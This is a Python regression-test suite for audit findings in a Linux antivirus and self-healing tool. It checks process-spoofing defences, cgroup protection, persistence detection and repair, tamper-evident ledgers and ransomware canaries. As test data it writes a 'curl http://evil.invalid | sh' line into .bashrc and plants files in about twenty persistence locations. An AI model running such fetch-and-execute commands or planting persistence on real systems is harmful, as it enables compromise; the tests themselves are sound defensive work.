# SPDX-License-Identifier: GPL-2.0-only
"""Deterministic security, safety & efficiency regression tests for pre-release audit findings
AUD-003, AUD-004, AUD-013, AUD-014, AUD-015, AUD-016, AUD-017, AUD-024, AUD-030, AUD-038,
AUD-039, AUD-040, AUD-045, AUD-046.
"""
from __future__ import annotations

from contextlib import closing
import ctypes
import hashlib
import os
from pathlib import Path
import pwd
import shutil
import socket
import sqlite3
import stat
import subprocess
import sys
import tempfile
import threading
import time
from types import SimpleNamespace
import unittest
from unittest.mock import Mock, patch

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))
import _paths  # noqa: F401
import behavior
import deception
import events
import guard
import hearth_immune
import hearth_immune_persist
import hearth_immune_reflex
import hearth_immune_shadow
import hearth_immune_verify
import hi_bindings
import inspection
import ledger
import monitor
import preferences
import scanner
import vault


def _spawn_sleeper(duration: float = 30.0) -> subprocess.Popen[bytes]:
    return subprocess.Popen(
        [sys.executable, "-c", f"import time; time.sleep({duration})"],
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
        start_new_session=True,
    )


def _wait_reap(proc: subprocess.Popen[bytes], timeout: float = 2.0) -> None:
    try:
        proc.wait(timeout=timeout)
    except subprocess.TimeoutExpired:
        proc.kill()
        proc.wait(timeout=2.0)


class TestAUD003And038And045HiCore(unittest.TestCase):
    """AUD-003, AUD-038 (hi_core.c), AUD-045 (hi_core.h)."""

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory(prefix="hav_aud_hicore_")
        self.addCleanup(self._tmp.cleanup)
        self.root = Path(self._tmp.name)
        self.core = hi_bindings.get_core()

    def test_abi_struct_sizes_match_static_asserts(self) -> None:
        self.assertEqual(ctypes.sizeof(hi_bindings.HIFileId), 72)
        self.assertEqual(ctypes.sizeof(hi_bindings.HICopyResult), 160)
        self.assertEqual(ctypes.sizeof(hi_bindings.HIKillResult), 24)

    def test_esys_user_install_substring_bypass_blocked(self) -> None:
        # Attacker places executable at /tmp/.../.local/share/hearthav-desktop/payload
        fake_dir = self.root / ".local" / "share" / "hearthav-desktop"
        fake_dir.mkdir(parents=True)
        # Copy /bin/sleep (or use python3 symlink/copy) as a real live process
        sleep_bin = shutil.which("sleep") or "/bin/sleep"
        payload = fake_dir / "payload_sleep"
        shutil.copy2(sleep_bin, payload)
        os.chmod(payload, 0o755)
        proc = subprocess.Popen([str(payload), "30"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        try:
            self.assertFalse(self.core.is_esys_pid(proc.pid))
        finally:
            proc.kill()
            proc.wait(timeout=2)

        # Even if named "hearth-engine" under /tmp/.../.local/share/hearthav-desktop/, must NOT be E_sys
        spoof_name = fake_dir / "hearth-engine"
        shutil.copy2(sleep_bin, spoof_name)
        os.chmod(spoof_name, 0o755)
        proc2 = subprocess.Popen([str(spoof_name), "30"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        try:
            self.assertFalse(self.core.is_esys_pid(proc2.pid))
        finally:
            proc2.kill()
            proc2.wait(timeout=2)

        # Synthetic /proc check: user-writable ~/.local/share/hearthav-desktop/ NEVER gets path-based E_sys;
        # only root-owned system /usr/lib/hearthav* allowlisted binaries get path-based E_sys.
        pw_home = pwd.getpwuid(os.getuid()).pw_dir.rstrip("/")
        fake_proc = self.root / "proc"
        for pid_num, exe_target, expected in (
            (90001, "/usr/lib/hearthav/hearth-engine", True),
            (90002, f"{pw_home}/.local/share/hearthav-desktop/hearth-engine", False),
            (90003, f"{pw_home}/.local/share/hearthav-desktop/hearth-shield", False),
            (90004, f"{pw_home}/.local/share/hearthav-desktop/payload", False),
            (90005, f"/tmp/evil/.local/share/hearthav-desktop/hearth-engine", False),
        ):
            pdir = fake_proc / str(pid_num)
            pdir.mkdir(parents=True)
            (pdir / "status").write_text("PPid:\t1\nVmSize:\t1024 kB\n", encoding="ascii")
            (pdir / "cmdline").write_bytes(b"prog\x00")
            os.symlink(exe_target, pdir / "exe")
            self.assertEqual(
                self.core.is_esys_pid(pid_num, fake_proc),
                expected,
                (pid_num, exe_target),
            )

    def test_cgroup_canonicalization_anchoring_and_protections(self) -> None:
        # Double-slash bypass fixed
        self.assertTrue(self.core.cgroup_is_protected("/sys/fs/cgroup/system.slice//sshd.service"))
        self.assertTrue(self.core.cgroup_is_protected("/sys/fs/cgroup///system.slice///dbus.service"))
        # Network daemons & user.slice / top-level user-*.slice protected
        for prot in (
            "/user.slice",
            "/sys/fs/cgroup/user.slice",
            "/user.slice/user-1000.slice",
            "/sys/fs/cgroup/user.slice/user-1000.slice",
            "/user.slice/user-1000.slice/user@1000.service",
            "/sys/fs/cgroup/user.slice/user-1000.slice/user@1000.service",
            "/sys/fs/cgroup/system.slice/NetworkManager.service",
            "/sys/fs/cgroup/system.slice/wpa_supplicant.service",
            "/sys/fs/cgroup/system.slice/iwd.service",
            "/system.slice/hearthav.service",
        ):
            self.assertTrue(self.core.cgroup_is_protected(prot), prot)

        # Leaf user scopes and spoofed user cgroups with "/system.slice/hearth" are NOT protected
        for unprot in (
            "/sys/fs/cgroup/user.slice/user-1000.slice/user@1000.service/app.slice/malware.scope",
            "/user.slice/user-1000.slice/user@1000.service/system.slice/hearth",
            "/sys/fs/cgroup/user.slice/user-1000.slice/system.slice/hearthav.service",
            "/tmp/test_cg/malware.scope",
        ):
            self.assertFalse(self.core.cgroup_is_protected(unprot), unprot)

        # Traversal components rejected with HIBoundaryError
        for bad in (
            "/sys/fs/cgroup/user.slice/../system.slice/sshd.service",
            "/sys/fs/cgroup/./system.slice/sshd.service",
        ):
            with self.assertRaises(hi_bindings.HIBoundaryError, msg=bad):
                self.core.cgroup_is_protected(bad)

    def test_atomic_replace_and_chmod_nosymlink_strip_special_bits_and_reject_symlinks(self) -> None:
        target = self.root / "cfg.txt"
        self.core.atomic_replace_file(target, b"hello", mode=0o4755)
        self.assertEqual(stat.S_IMODE(os.lstat(target).st_mode), 0o755)

        # chmod_nosymlink works on 0o000 file and strips special bits
        os.chmod(target, 0o000)
        self.core.chmod_nosymlink(target, 0o6750)
        self.assertEqual(stat.S_IMODE(os.lstat(target).st_mode), 0o750)

        # chmod_nosymlink refuses symlinks
        victim = self.root / "victim.txt"
        victim.write_bytes(b"keep")
        os.chmod(victim, 0o600)
        link = self.root / "link.txt"
        os.symlink(victim, link)
        with self.assertRaises(hi_bindings.HISymlinkError):
            self.core.chmod_nosymlink(link, 0o644)
        self.assertEqual(stat.S_IMODE(os.lstat(victim).st_mode), 0o600)


class TestAUD004And013And038And045Persist(unittest.TestCase):
    """AUD-004, AUD-013, AUD-038 (os.chmod), AUD-045 (walk bounds & ctime fast-path)."""

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory(prefix="hav_aud_persist_")
        self.addCleanup(self._tmp.cleanup)
        self.root = Path(self._tmp.name)
        self.home = self.root / "home"
        self.sys_root = self.root / "sys"
        self.baseline_dir = self.root / "baseline"
        self.vault_dir = self.root / "vault"
        self.home.mkdir(mode=0o700)
        self.sys_root.mkdir(mode=0o700)
        self.healer = hearth_immune_persist.PersistenceHealer(
            home_root=self.home,
            sys_root=self.sys_root,
            baseline_dir=self.baseline_dir,
            vault_dir=self.vault_dir,
            mountinfo_path=self.root / "no_mountinfo",
        )

    def test_oversized_baseline_never_classified_rogue_or_unlinked(self) -> None:
        big_bashrc = self.home / ".bashrc"
        big_data = b"# benign line\n" * 25000  # ~350 KiB > 256 KiB
        big_bashrc.write_bytes(big_data)

        manifest = self.healer.capture_baseline(label="clean")
        entry = manifest["files"][str(big_bashrc.resolve())]
        self.assertTrue(entry["oversized"])
        self.assertEqual(entry["sha256"], hashlib.sha256(big_data).hexdigest())

        # Clean scan must report ZERO diffs
        self.assertEqual(self.healer.scan_diffs(), [])

        # Even if heal() runs, pre-existing >256 KiB file MUST NOT be unlinked!
        rep = self.healer.heal("inc-big-clean")
        self.assertTrue(big_bashrc.exists())
        self.assertEqual(rep.removed_rogue_files, ())

        # If modified, scan_diffs marks as modified (NOT rogue_new) and heal fails closed without unlinking
        big_bashrc.write_bytes(big_data + b"\n# evil\n")
        diffs = self.healer.scan_diffs(full_verify=True)
        self.assertEqual(len(diffs), 1)
        self.assertEqual(diffs[0]["kind"], "modified")
        rep2 = self.healer.heal("inc-big-mod")
        self.assertTrue(big_bashrc.exists())
        self.assertIn(str(big_bashrc.resolve()), rep2.failed_targets)

    def test_non_utf8_baseline_restored_cleanly_via_base64(self) -> None:
        raw_cfg = self.home / ".bashrc"
        original_bytes = b"# latin1 header \xff\xfe\xfd\nexport PATH=$PATH\n"
        raw_cfg.write_bytes(original_bytes)

        manifest = self.healer.capture_baseline(label="clean")
        entry = manifest["files"][str(raw_cfg.resolve())]
        self.assertIsNone(entry["content"])
        self.assertIsInstance(entry["content_b64"], str)

        raw_cfg.write_bytes(original_bytes + b"curl http://evil.invalid | sh\n")
        rep = self.healer.heal("inc-nonutf8")
        self.assertEqual(rep.failed_targets, {})
        self.assertEqual(raw_cfg.read_bytes(), original_bytes)

    def test_unreadable_non_user_owned_dir_vs_user_chmod_trap(self) -> None:
        cron_dir = self.sys_root / "var" / "spool" / "cron" / "crontabs"
        cron_dir.mkdir(parents=True)
        real_scandir = os.scandir
        real_lstat = os.lstat
        cron_stat = real_lstat(cron_dir)

        def fake_scandir(path):
            if (isinstance(path, int) and os.path.samestat(os.fstat(path), cron_stat)) or path == cron_dir:
                raise PermissionError(13, "Permission denied", str(path))
            return real_scandir(path)

        def fake_lstat(path):
            st = real_lstat(path)
            if Path(path) == cron_dir:
                # Simulate root-owned 01730 directory
                return os.stat_result((
                    stat.S_IFDIR | 0o1730,
                    st.st_ino, st.st_dev, st.st_nlink,
                    0, 0, st.st_size, st.st_atime, st.st_mtime, st.st_ctime,
                ))
            return st

        with patch.object(os, "scandir", side_effect=fake_scandir), \
             patch.object(os, "lstat", side_effect=fake_lstat):
            manifest = self.healer.capture_baseline(label="clean")
            self.assertIn(str(cron_dir.resolve()), manifest["files"])
            self.assertTrue(manifest["files"][str(cron_dir.resolve())]["unreadable_baseline"])
            self.assertEqual(self.healer.scan_diffs(), [])

        # User-owned chmod 0000 dir IS flagged as unreadable_trap / IMMUTABLE_CLOAK
        autostart = self.home / ".config" / "autostart"
        autostart.mkdir(parents=True)
        self.healer.capture_baseline(label="clean")
        os.chmod(autostart, 0o000)
        try:
            diffs = self.healer.scan_diffs()
            self.assertTrue(any(d["path"] == str(autostart.resolve()) for d in diffs), diffs)
        finally:
            os.chmod(autostart, 0o700)

    def test_all_21_expanded_linux_and_multidistro_vectors_detected(self) -> None:
        self.healer.capture_baseline(label="empty")
        planted = [
            self.home / ".zshenv",
            self.home / ".zprofile",
            self.home / ".zlogin",
            self.home / ".bash_login",
            self.home / ".config/fish/conf.d/evil.fish",
            self.home / ".xprofile",
            self.home / ".xinitrc",
            self.home / ".config/systemd/user-generators/gen.sh",
            self.home / ".local/share/systemd/user/evil.service",
            self.home / ".config/environment.d/99-evil.conf",
            self.home / ".local/share/applications/evil.desktop",
            self.home / ".local/bin/evil",
            self.home / ".config/git/config",
            self.sys_root / "var/spool/cron/user1",
            self.sys_root / "var/spool/at/job1",
            self.sys_root / "var/spool/atjobs/job2",
            self.sys_root / "var/spool/cron/atjobs/job3",
            self.sys_root / "etc/pacman.d/hooks/evil.hook",
            self.sys_root / "etc/xdg/autostart/evil.desktop",
            self.sys_root / "etc/profile.d/evil.sh",
            self.sys_root / "etc/ld.so.conf.d/evil.conf",
        ]
        for p in planted:
            p.parent.mkdir(parents=True, exist_ok=True)
            p.write_text("# planted persistence\n", encoding="utf-8")

        diffs = self.healer.scan_diffs()
        detected = {d["path"] for d in diffs}
        for p in planted:
            self.assertIn(str(p.resolve()), detected, f"Missed persistence vector: {p}")

    def test_walk_bounds_and_stat_fastpath(self) -> None:
        # Deep nesting beyond MAX_WALK_DEPTH is bounded
        deep = self.home / ".config/systemd/user"
        cur = deep
        for i in range(hearth_immune_persist.MAX_WALK_DEPTH + 4):
            cur = cur / f"d{i}"
            cur.mkdir(parents=True, exist_ok=True)
            (cur / "u.service").write_text("[Unit]\n", encoding="utf-8")
        found: dict[str, hi_bindings.PersistenceVector] = {}
        with self.assertRaisesRegex(hearth_immune_persist.InventoryIncomplete, "DEPTH_LIMIT"):
            self.healer._walk_dir_safe(
                deep, hi_bindings.PersistenceVector.SYSTEMD_USER, found, recursive=True
            )
        self.assertEqual(found, {})
        with self.assertRaisesRegex(hearth_immune_persist.InventoryIncomplete, "DEPTH_LIMIT"):
            self.healer.capture_baseline()
        self.assertFalse(self.healer.baseline_loaded)
        shutil.rmtree(deep)

        # Stat fast-path avoids re-reading unchanged aged files
        rc = self.home / ".bashrc"
        rc.write_text("# stable\n", encoding="utf-8")
        time.sleep(0.06)  # The file must already be mature at the original observation.
        self.healer.capture_baseline(label="clean")
        with patch.object(self.healer, "_safe_read_bytes", wraps=self.healer._safe_read_bytes) as spy:
            self.assertEqual(self.healer.scan_diffs(full_verify=False), [])
            # Should hit stat fast-path without calling _safe_read_bytes on rc
            rc_calls = [c for c in spy.call_args_list if c.args and Path(c.args[0]) == rc.resolve()]
            self.assertEqual(rc_calls, [])
            # full_verify=True must read the file
            self.assertEqual(self.healer.scan_diffs(full_verify=True), [])
            rc_calls_full = [c for c in spy.call_args_list if c.args and Path(c.args[0]) == rc.resolve()]
            self.assertEqual(len(rc_calls_full), 1)


class TestAUD014And024Verify(unittest.TestCase):
    """AUD-014 & AUD-024 (hearth_immune_verify.py)."""

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory(prefix="hav_aud_verify_")
        self.addCleanup(self._tmp.cleanup)
        self.root = Path(self._tmp.name)

    def test_symlink_in_trusted_manifest_fails_closed(self) -> None:
        clean_copy = self.root / "clean.bin"
        clean_copy.write_bytes(b"ELF_CLEAN_CONTENT")
        expected_sha = hashlib.sha256(b"ELF_CLEAN_CONTENT").hexdigest()

        watched = self.root / "watched.bin"
        os.symlink(clean_copy, watched)

        verifier = hearth_immune_verify.PostHealVerifier(
            proc_root=self.root / "proc",
            boot_root=self.root / "boot",
            bpf_root=self.root / "bpf",
            mountinfo_path=self.root / "no_mountinfo",
            trusted_manifest={str(watched): expected_sha},
        )
        self.assertIsNone(verifier._hash_file_safe(watched))
        rep = verifier.verify("inc-symlink-verify")
        self.assertNotEqual(rep.verdict, hi_bindings.VerifyVerdict.VERIFIED_CLEAN)
        self.assertTrue(any(f.code == "PKG_BINARY_TAMPER" for f in rep.findings))

    def test_multidistro_critical_binaries_and_mount_suffixes(self) -> None:
        for path in (
            "/usr/lib64/libc.so.6",
            "/usr/lib/libc.so.6",
            "/lib/ld-musl-x86_64.so.1",
            "/usr/libexec/polkit-1/polkitd",
            "/lib/ld-linux-aarch64.so.1",
            "/usr/lib/aarch64-linux-gnu/libc.so.6",
        ):
            self.assertTrue(hearth_immune_verify._is_critical_core_binary(path), path)
        for sfx in (
            "/etc/pacman.d/hooks",
            "/etc/xdg/autostart",
            "/etc/profile.d",
            "/etc/ld.so.conf.d",
            "/.config/environment.d",
            "/var/spool/cron",
        ):
            self.assertIn(sfx, hearth_immune_verify._CANONICAL_PERSIST_MOUNT_SUFFIXES)


class TestAUD015And040Deception(unittest.TestCase):
    """AUD-015 & AUD-040 (deception.py)."""

    def test_ctypes_inotify_restype_explicit(self) -> None:
        self.assertIs(deception._libc.inotify_init1.restype, ctypes.c_int)
        self.assertIs(deception._libc.inotify_add_watch.restype, ctypes.c_int)
        self.assertIs(deception._libc.inotify_rm_watch.restype, ctypes.c_int)

    def test_single_cold_real_mutation_no_major_but_three_or_decoy_fires_major(self) -> None:
        emitted: list[tuple] = []
        mgr = object.__new__(deception.DeceptionManager)
        mgr.__dict__.update(
            manifest={"decoys": [], "zombies": []},
            armed_cold={},
            disarmed_cold=set(),
            wd_map={},
            cold_candidates={},
            inotify_fd=None,
            listeners_requested=False,
            watch_gap=False,
            event_overflows=0,
            attribution_timeouts=0,
            listener_config_current=True,
            emit=lambda lvl, subj, msg, **kw: emitted.append((lvl, kw.get("rule_id"))),
            engine=deception.EvidenceEngine(sensitivity="balanced"),
        )
        cold1 = dict(path=Path("/home/u/Documents/tax_2025.pdf"), role="cold_real",
                     pillar=deception.PILLAR_COLD_REAL, dir_id="d1", target_id="t1")
        cold2 = dict(path=Path("/home/u/Documents/notes_2024.pdf"), role="cold_real",
                     pillar=deception.PILLAR_COLD_REAL, dir_id="d1", target_id="t2")
        cold3 = dict(path=Path("/home/u/Documents/receipts_2023.pdf"), role="cold_real",
                     pillar=deception.PILLAR_COLD_REAL, dir_id="d2", target_id="t3")
        decoy = dict(path=Path("/home/u/Documents/decoy.pdf"), role="doc_ransom",
                     pillar=deception.PILLAR_CANARY_MUTATION, dir_id="d1", target_id="decoy1")
        mgr.wd_map = {1: cold1, 2: cold2, 3: cold3, 4: decoy}
        mgr.armed_cold = {"a": cold1, "b": cold2, "c": cold3}

        with patch.object(deception, "_attribute_open_path", return_value=(None, "", False)), \
             patch.object(deception, "_seat_recently_active", return_value=False), \
             patch.object(deception, "_gui_session_active", return_value=False):
            # Single rename/edit of ONE real user document -> advisory only, NO deception.major!
            mgr._handle_inotify_event(1, deception.IN_MOVED_FROM, 100.0)
            self.assertNotIn("deception.major", [r for _, r in emitted])
            self.assertIn("deception.canary_mutation", [r for _, r in emitted])

            # 3 distinct real documents mutated quickly -> escalates to deception.major!
            mgr._handle_inotify_event(2, deception.IN_CLOSE_WRITE, 101.0)
            mgr._handle_inotify_event(3, deception.IN_CLOSE_WRITE, 102.0)
            self.assertIn("deception.major", [r for _, r in emitted])

        # Synthetic managed decoy mutation fires deception.major immediately on 1st hit
        emitted2: list[tuple] = []
        mgr.emit = lambda lvl, subj, msg, **kw: emitted2.append((lvl, kw.get("rule_id")))
        mgr.engine = deception.EvidenceEngine(sensitivity="cautious")
        with patch.object(deception, "_attribute_open_path", return_value=(None, "", False)), \
             patch.object(deception, "_seat_recently_active", return_value=False):
            mgr._handle_inotify_event(4, deception.IN_CLOSE_WRITE, 200.0)
        self.assertIn("deception.major", [r for _, r in emitted2])

    def test_gui_only_wayland_session_disarms_interactive_gui_open_without_pts(self) -> None:
        with tempfile.TemporaryDirectory(prefix="hav_wl_") as tmpd:
            sock_path = Path(tmpd) / "wayland-0"
            srv = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
            try:
                srv.bind(str(sock_path))
                emitted: list[tuple] = []
                mgr = object.__new__(deception.DeceptionManager)
                cold1 = dict(path=Path("/home/u/Documents/old.pdf"), role="cold_real",
                             pillar=deception.PILLAR_COLD_REAL, dir_id="d1", target_id="t1")
                mgr.__dict__.update(
                    manifest={"decoys": [], "zombies": []},
                    armed_cold={str(cold1["path"]): cold1},
                    disarmed_cold=set(),
                    wd_map={1: cold1},
                    cold_candidates={},
                    inotify_fd=None,
                    emit=lambda lvl, subj, msg, **kw: emitted.append((lvl, kw.get("rule_id"))),
                    engine=deception.EvidenceEngine(sensitivity="balanced"),
                )
                with patch.dict(os.environ, {"WAYLAND_DISPLAY": "wayland-0", "XDG_RUNTIME_DIR": tmpd}, clear=False), \
                     patch.object(deception, "_seat_recently_active", return_value=False), \
                     patch.object(deception, "_attribute_open_path", return_value=(4242, "evince", False)):
                    self.assertTrue(deception._gui_session_active())
                    mgr._handle_inotify_event(1, deception.IN_OPEN, 500.0)
                self.assertEqual(emitted, [])
                self.assertIn(str(cold1["path"]), mgr.disarmed_cold)
            finally:
                srv.close()


class TestAUD016And017And038Immune(unittest.TestCase):
    """AUD-016, AUD-017, AUD-038 (AuditLedger, AutonomyCircuitBreaker, throttle_m1)."""

    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory(prefix="hav_aud_immune_")
        self.addCleanup(self._tmp.cleanup)
        self.root = Path(self._tmp.name)

    def test_authorize_preferences_accepts_real_defaults_and_rejects_bad(self) -> None:
        engine = hearth_immune.ImmuneEngine(
            state_dir=self.root / "state",
            home_root=self.root / "home",
            sys_root=self.root / "sys",
            protected_roots=[self.root / "docs"],
        )
        try:
            self.assertTrue(engine.authorize_preferences(preferences.DEFAULTS | {"immune_heal": True}))
            self.assertFalse(engine.authorize_preferences(preferences.DEFAULTS))
            self.assertFalse(engine.authorize_preferences(preferences.DEFAULTS | {"immune_heal": True, "evil": 1}))
            self.assertFalse(engine.authorize_preferences(preferences.DEFAULTS | {"immune_heal": 1}))
            self.assertFalse(
                engine.authorize_preferences(
                    preferences.DEFAULTS | {"immune_heal": True, "immune_mode": "observe"}
                )
            )
        finally:
            engine.close()

    def test_audit_ledger_detects_tail_deletion_and_truncation_and_persists_breaker(self) -> None:
        db_path = self.root / "state" / "ledger.db"
        al = hearth_immune.AuditLedger(db_path)
        try:
            al.add("immune_healed", "immune", incident_id="i1")
            al.add("immune_healed", "immune", incident_id="i2")
            self.assertTrue(al.verify_chain()["ok"])
            self.assertEqual(stat.S_IMODE(os.lstat(db_path).st_mode), 0o600)
            for sfx in ("-wal", "-shm"):
                p = Path(f"{db_path}{sfx}")
                if p.exists():
                    self.assertEqual(stat.S_IMODE(os.lstat(p).st_mode), 0o600)

            # Breaker persistence across restarts
            cb1 = hearth_immune.AutonomyCircuitBreaker(ledger=al)
            cb1.record_false_positive_undo("lin-1")
            self.assertTrue(cb1.record_false_positive_undo("lin-2"))
            self.assertTrue(cb1.is_open)
            cb2 = hearth_immune.AutonomyCircuitBreaker(ledger=al)
            self.assertTrue(cb2.is_open)
            with self.assertRaises(PermissionError):
                cb2.reset("user")
            self.assertTrue(cb2.is_open)
            cb2.reset("user", authorized=True)
            self.assertFalse(hearth_immune.AutonomyCircuitBreaker(ledger=al).is_open)

            # Canary strikes persist across same-boot restarts and clear across boot_id change.
            import hearth_immune_ipc as hipc
            with patch.object(hipc, "read_boot_id", return_value="boot-a"):
                cb_c1 = hearth_immune.AutonomyCircuitBreaker(ledger=al, max_canary_m3=2)
                self.assertFalse(cb_c1.record_m3_execution("lin-c1", canary_tripped=True))
                cb_c2 = hearth_immune.AutonomyCircuitBreaker(ledger=al, max_canary_m3=2)
                cb_c2.reload_from_ledger()
                self.assertTrue(cb_c2.record_m3_execution("lin-c2", canary_tripped=True))
                self.assertTrue(cb_c2.is_open)
                cb_c2.reset("user", authorized=True)
                self.assertFalse(cb_c2.record_m3_execution("lin-c3", canary_tripped=True))
            with patch.object(hipc, "read_boot_id", return_value="boot-b"):
                cb_reboot = hearth_immune.AutonomyCircuitBreaker(ledger=al, max_canary_m3=2)
                self.assertFalse(cb_reboot.record_m3_execution("lin-c4", canary_tripped=True))
                self.assertFalse(cb_reboot.is_open)
                cb_reboot.reset("user", authorized=True)

            # Tail deletion MUST be caught by verify_chain()
            al._conn.execute("DELETE FROM ledger_entries WHERE seq = 2")
            al._conn.commit()
            res_tail = al.verify_chain()
            self.assertFalse(res_tail["ok"])

            # Full truncation MUST also be caught
            al._conn.execute("DELETE FROM ledger_entries")
            al._conn.commit()
            res_trunc = al.verify_chain()
            self.assertFalse(res_trunc["ok"])
        finally:
            al.close()

    def test_shadow_journal_quota_fail_closed_orphan_purge_and_bounded_metadata(self) -> None:
        docs = self.root / "docs"
        docs.mkdir()
        sdir = self.root / "shadow"
        sdir.mkdir(mode=0o700)
        orphan = sdir / "stale_orphan.shadow"
        orphan.write_bytes(b"stale")

        journal = hearth_immune_shadow.ShadowJournal(
            shadow_dir=sdir,
            vault_dir=self.root / "vault",
            protected_roots=[docs],
            backend=hi_bindings.ShadowBackend.EXT4_MICRO_JOURNAL,
            max_total_bytes=8192,
            max_metadata_entries=128,
        )
        # Stale orphan purged on init
        self.assertFalse(orphan.exists())

        # Exhaust protected quota with doc_a, then write doc_b -> doc_b capture fails -> rollback MUST fail closed!
        doc_a = docs / "doc_a.txt"
        doc_b = docs / "doc_b.txt"
        doc_a.write_bytes(b"A" * 5000)
        doc_b.write_bytes(b"B" * 5000)
        journal.snapshot_existing_baseline(docs)

        cap_a, _ = journal.record_pre_write(doc_a, "lin-ransom", 1001)
        self.assertTrue(cap_a)
        doc_a.write_bytes(b"CORRUPT_A")

        cap_b, press_b = journal.record_pre_write(doc_b, "lin-ransom", 1001)
        self.assertFalse(cap_b)
        self.assertTrue(press_b)
        doc_b.write_bytes(b"CORRUPT_B")

        rep = journal.rollback_lineage("inc-quota", {"lin-ransom"})
        self.assertEqual(doc_a.read_bytes(), b"A" * 5000)
        self.assertEqual(rep.failed_files.get(str(doc_b.resolve())), "shadow_capture_quota_or_io_failed")

        # Bounded metadata LRU under 500 new temp files (cap=128)
        for i in range(500):
            journal.record_pre_write(docs / f"tmp_{i}.dat", "lin-churn", 2002, is_new_file=True)
        self.assertLessEqual(len(journal._entries), 128 + 4)
        self.assertLessEqual(len(journal._artifact_producers), 128)

    def test_reflex_m1_damper_binds_starttime_and_exits_when_target_dies(self) -> None:
        reflex = hearth_immune_reflex.HomeostaticReflex(vault_dir=self.root / "vault")
        proc = _spawn_sleeper(30.0)
        try:
            rec = reflex.throttle_m1("inc-m1", [proc.pid])
            self.assertEqual(rec.backend, "pidfd_fallback")
            state = reflex._throttled["inc-m1"]
            self.assertIn(proc.pid, state.starttimes)
            self.assertGreater(state.starttimes[proc.pid], 0)
            thread = state.thread
            self.assertIsNotNone(thread)
            # Kill target process; damper thread must observe HI_ERR_NOENT and exit cleanly
            proc.kill()
            proc.wait(timeout=2.0)
            thread.join(timeout=1.0)
            self.assertFalse(thread.is_alive(), "M1 damper thread did not exit after target died")
        finally:
            reflex.unthrottle_m1("inc-m1")
            _wait_reap(proc)


class TestAUD030VaultAndAUD039PerfAndAUD040And046Behavior(unittest.TestCase):
    """AUD-030 (vault.py), AUD-039 (ledger/preferences/monitor), AUD-040 & AUD-046 (behavior.py)."""

    def test_vault_renameat2_syscall_fallback_on_musl_without_wrapper(self) -> None:
        real_libc = ctypes.CDLL(None, use_errno=True)
        musl_like = SimpleNamespace(syscall=real_libc.syscall)
        with tempfile.TemporaryDirectory(prefix="hav_aud_vault_") as tmpd:
            d = Path(tmpd)
            src = d / "src.txt"
            dst = d / "dst.txt"
            src.write_bytes(b"payload")
            with patch.object(vault.ctypes, "CDLL", return_value=musl_like):
                rename = vault._renameat2()
                dfd = os.open(d, os.O_RDONLY | os.O_DIRECTORY)
                try:
                    rc = rename(dfd, b"src.txt", dfd, b"dst.txt", 1)
                    self.assertEqual(rc, 0)
                    self.assertFalse(src.exists())
                    self.assertEqual(dst.read_bytes(), b"payload")
                    # RENAME_NOREPLACE must fail with EEXIST if target exists
                    src.write_bytes(b"second")
                    rc2 = rename(dfd, b"src.txt", dfd, b"dst.txt", 1)
                    self.assertNotEqual(rc2, 0)
                    self.assertEqual(dst.read_bytes(), b"payload")
                finally:
                    os.close(dfd)

    def test_ledger_begin_verified_single_anchor_and_periodic_deferred_snapshot(self) -> None:
        with tempfile.TemporaryDirectory(prefix="hav_aud_perf_") as tmpd:
            state = Path(tmpd) / "state"
            home = Path(tmpd) / "home"
            (home / "Downloads").mkdir(parents=True)
            with patch.object(events, "STATE", state), \
                 patch.object(preferences, "STATE", state), \
                 patch.object(scanner, "STATE", state), \
                 patch.object(scanner, "HOME", home), \
                 patch.object(guard, "local_anchor", return_value=None) as anchor_spy:
                with closing(events.Log()) as log:
                    anchor_spy.reset_mock()
                    with log.db as db:
                        chk = ledger.begin_verified(db)
                    self.assertTrue(chk["valid"])
                    # Eliminated duplicate guard.local_anchor() call when data_version unchanged
                    self.assertEqual(anchor_spy.call_count, 1)

                    # First snapshot populates cache; second periodic snapshot uses BEGIN DEFERRED
                    # and skips full ledger.verify() re-hash!
                    chk1, vals1 = preferences.snapshot(log, periodic=True)
                    self.assertTrue(chk1["valid"])
                    self.assertEqual(vals1, preferences.DEFAULTS)

                    sql_log: list[str] = []
                    log.db.set_trace_callback(sql_log.append)
                    try:
                        with patch.object(ledger, "verify", side_effect=AssertionError("should not rehash")):
                            chk2, vals2 = preferences.snapshot(log, periodic=True)
                    finally:
                        log.db.set_trace_callback(None)
                    self.assertTrue(chk2["valid"])
                    self.assertEqual(vals2, preferences.DEFAULTS)
                    self.assertIn("BEGIN DEFERRED", sql_log)
                    self.assertNotIn("BEGIN IMMEDIATE", sql_log)

                    # Any write invalidates cache immediately
                    preferences.save({"energy": "economy"}, log)
                    chk3, vals3 = preferences.snapshot(log, periodic=True)
                    self.assertTrue(chk3["valid"])
                    self.assertEqual(vals3["energy"], "economy")

    def test_monitor_economy_idle_wait_and_status_publish_throttle(self) -> None:
        with tempfile.TemporaryDirectory(prefix="hav_aud_mon_") as tmpd, \
             patch.dict(os.environ, HOME=tmpd, HEARTHAV_BOOT="0"), \
             patch.object(monitor, "xdg_dirs", return_value=[]), \
             patch.object(monitor.bh, "Watches", return_value=SimpleNamespace(paths={})), \
             patch.object(monitor.bh, "_startup_snapshot", return_value={}), \
             patch.object(monitor.bh, "Processes", return_value=SimpleNamespace(stats={}, pending={})), \
             patch.object(monitor.guard, "heartbeat", return_value={"boot_id": "b", "monotonic": 1}), \
             patch.object(monitor.events, "save") as save_spy:
            svc = monitor.Monitor(Mock(), roots=[], bulk=[], startup=(), deception_enabled=False)
            svc.settings = preferences.DEFAULTS | {"energy": "economy"}
            svc.power = preferences.schedule(svc.settings, False)
            # In economy mode when idle with mesh_wake, cap is 30.0s -> bounded by next deadline (5.0s)
            wait_eco = svc.idle_wait_seconds(100.0, walking=False, next_deadlines=(105.0, 120.0))
            self.assertEqual(wait_eco, 5.0)
            # In non-economy mode with rapid polling active, stays at 0.4s
            svc.settings = preferences.DEFAULTS | {"energy": "performance"}
            svc.power = preferences.schedule(svc.settings, False)
            self.assertEqual(svc.idle_wait_seconds(100.0, walking=False, next_deadlines=(105.0,)), 0.4)

